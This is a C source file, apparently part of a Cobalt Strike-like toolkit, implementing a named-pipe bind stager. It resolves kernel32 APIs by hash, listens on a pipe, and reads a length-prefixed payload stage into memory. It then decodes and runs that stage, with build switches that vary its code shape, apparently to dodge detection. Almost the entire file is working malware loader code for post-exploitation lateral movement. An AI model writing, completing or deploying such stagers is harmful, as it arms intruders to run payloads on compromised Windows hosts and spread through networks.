/* stagers/pipe.c - what a windows/beacon_bind_pipe listener stages with.
 *
 * The stager is the SERVER of the named pipe its configuration names (record
 * STG_T_EXTRA: \\.\pipe\<name>, as the team server writes it) and takes one
 * connection. The party that stages it - a beacon that was told to stage it
 * over the pipe (TaskBeacon.StagePipe; commands.cpp,
 * command_stage_payload_smb, on the beacon's side) - opens the pipe and
 * writes
 *
 *     u32 length, length bytes
 *
 * The pipe is duplex, of byte type and byte read mode (the official stager
 * made it a message pipe and read until the client went away: it needed the
 * client's disconnect to know it was done, and a client that lingered held
 * it there). Here the length says when it is done: four bytes first, then
 * that many, and the handle is closed.
 *
 * What comes is the stage in the form every stager of ours takes it
 * (stager.h, STG_M_DECODE): [key][length ^ key][words], decoded by stg_go.
 * The official pipe stager was handed xor.bin in front of the stage to do
 * that decoding for it.
 *
 * Everything is in kernel32: CreateNamedPipeA, ConnectNamedPipe, ReadFile,
 * CloseHandle, by hash.
 *
 * What the thread ends with (stager.h has the numbers): STG_E_API for a
 * kernel32 function not found, STG_E_IO + 1 CreateNamedPipeA, + 2
 * ConnectNamedPipe, + 3 the four bytes of the length, + 4 the stage itself;
 * STG_E_STAGE for a length the buffer has no room for, and what stg_go
 * returns for a stage that does not hold up. */

typedef STG_PTR (__stdcall *STG_CREATENAMEDPIPEA)(const char *, unsigned long, unsigned long, unsigned long,
                                                  unsigned long, unsigned long, unsigned long, void *);
typedef int     (__stdcall *STG_CONNECTNAMEDPIPE)(STG_PTR, void *);
/* five arguments, the last one the OVERLAPPED pointer (null here): a first
 * version declared four, and ReadFile took what lay behind the fourth on
 * the stack for an OVERLAPPED - an address inside kernel32 - and faulted
 * writing into it (stg_dbg.py, 2026-12-08) */
typedef int     (__stdcall *STG_READFILE)(STG_PTR, void *, unsigned long, unsigned long *, void *);
typedef int     (__stdcall *STG_CLOSEHANDLE)(STG_PTR);

#define STG_PIPE_DUPLEX    3                         /* PIPE_ACCESS_DUPLEX */
#define STG_PIPE_INSTANCES 255                      /* PIPE_UNLIMITED_INSTANCES: a second stager of the same name may listen too */
#define STG_INVALID        (~(STG_PTR)0)            /* INVALID_HANDLE_VALUE */

/* read until `n` bytes are in: a pipe hands over what was written to it, in
 * pieces no longer than a chunk (the caller never asks for more) */
STG_NOINLINE int stg_read_all(STG_READFILE read, STG_PTR from, unsigned char * to, unsigned long n) {
    while (n != 0) {
        unsigned long got = 0;
        if (!read(from, to, n, &got, 0) || got == 0)
            return 0;
        to += got;
        n -= got;
    }
    return 1;
}

unsigned long stg_run(struct stg * s) {
    STG_CREATENAMEDPIPEA CreateNamedPipeA;
    STG_CONNECTNAMEDPIPE ConnectNamedPipe;
    STG_READFILE        ReadFile;
    STG_CLOSEHANDLE     CloseHandle;
    STG_PTR pipe = STG_INVALID;
    unsigned char head[4];
    unsigned long len, left, n, code;

#if STG_S_ORDER == 0
    CreateNamedPipeA = (STG_CREATENAMEDPIPEA)stg_export(s->kern, STG_H_CreateNamedPipeA);
    ConnectNamedPipe = (STG_CONNECTNAMEDPIPE)stg_export(s->kern, STG_H_ConnectNamedPipe);
    ReadFile         = (STG_READFILE)stg_export(s->kern, STG_H_ReadFile);
    CloseHandle      = (STG_CLOSEHANDLE)stg_export(s->kern, STG_H_CloseHandle);
#elif STG_S_ORDER == 1
    CloseHandle      = (STG_CLOSEHANDLE)stg_export(s->kern, STG_H_CloseHandle);
    ReadFile         = (STG_READFILE)stg_export(s->kern, STG_H_ReadFile);
    ConnectNamedPipe = (STG_CONNECTNAMEDPIPE)stg_export(s->kern, STG_H_ConnectNamedPipe);
    CreateNamedPipeA = (STG_CREATENAMEDPIPEA)stg_export(s->kern, STG_H_CreateNamedPipeA);
#else
    ReadFile         = (STG_READFILE)stg_export(s->kern, STG_H_ReadFile);
    CloseHandle      = (STG_CLOSEHANDLE)stg_export(s->kern, STG_H_CloseHandle);
    CreateNamedPipeA = (STG_CREATENAMEDPIPEA)stg_export(s->kern, STG_H_CreateNamedPipeA);
    ConnectNamedPipe = (STG_CONNECTNAMEDPIPE)stg_export(s->kern, STG_H_ConnectNamedPipe);
#endif
    if (!((STG_PTR)(void *)CreateNamedPipeA & (STG_PTR)(void *)ConnectNamedPipe & (STG_PTR)(void *)ReadFile & (STG_PTR)(void *)CloseHandle))
        return STG_E_API;

    /* PIPE_TYPE_BYTE | PIPE_READMODE_BYTE, blocking: the three zeros behind
     * the instance count are the two buffer sizes and the default time-out -
     * a zero size is the system's choice, as the client's writes are what
     * sets the pace */
#if STG_S_RESERVE == 0
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
    pipe = CreateNamedPipeA(s->text + STG_O_EXTRA, STG_PIPE_DUPLEX, 0, STG_PIPE_INSTANCES, 0, 0, 0, 0);
    if (pipe == STG_INVALID)
        return stg_fail(s, STG_E_IO + 1);
#if STG_S_RESERVE != 0
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
    if (s->base == NULL) {
        CloseHandle(pipe);
        return stg_fail(s, STG_E_ALLOC);
    }

    code = STG_E_IO + 2;
    for (;;) {
        if (!ConnectNamedPipe(pipe, 0))
            break;
        if (!stg_read_all(ReadFile, pipe, head, 4)) {
            code = STG_E_IO + 3;
            break;
        }
        /* the length, little-endian (a shape: four bytes one at a time, the
         * four at once, or two and two - the machine is little-endian too) */
#if STG_S_TEXT == 0
        len = (unsigned long)head[0] | ((unsigned long)head[1] << 8) | ((unsigned long)head[2] << 16) | ((unsigned long)head[3] << 24);
#elif STG_S_TEXT == 1
        len = *(unsigned long *)head;
#else
        len = (unsigned long)*(unsigned short *)head | ((unsigned long)*(unsigned short *)(head + 2) << 16);
#endif
        if (len == 0) {
            code = STG_E_SHORT;
            break;
        }
        /* a length the buffer has no room for, a chunk of room to spare
         * (stg_commit makes fill + one chunk writable) */
        if (len + STG_CHUNK > STG_RESERVE) {
            code = STG_E_STAGE;
            break;
        }
        left = len;
        while (left != 0) {
            n = left > STG_CHUNK ? STG_CHUNK : left;
            if (!stg_commit(s)) {
                code = STG_E_ALLOC;
                goto done;
            }
            if (!stg_read_all(ReadFile, pipe, s->base + s->fill, n)) {
                code = STG_E_IO + 4;
                goto done;
            }
            s->fill += n;
            left -= n;
        }
        code = stg_go(s, s->base);
        /* when stg_go comes back it has given the buffer up itself */
        s->base = NULL;
        break;
    }
done:
    CloseHandle(pipe);
    return stg_fail(s, code);
}
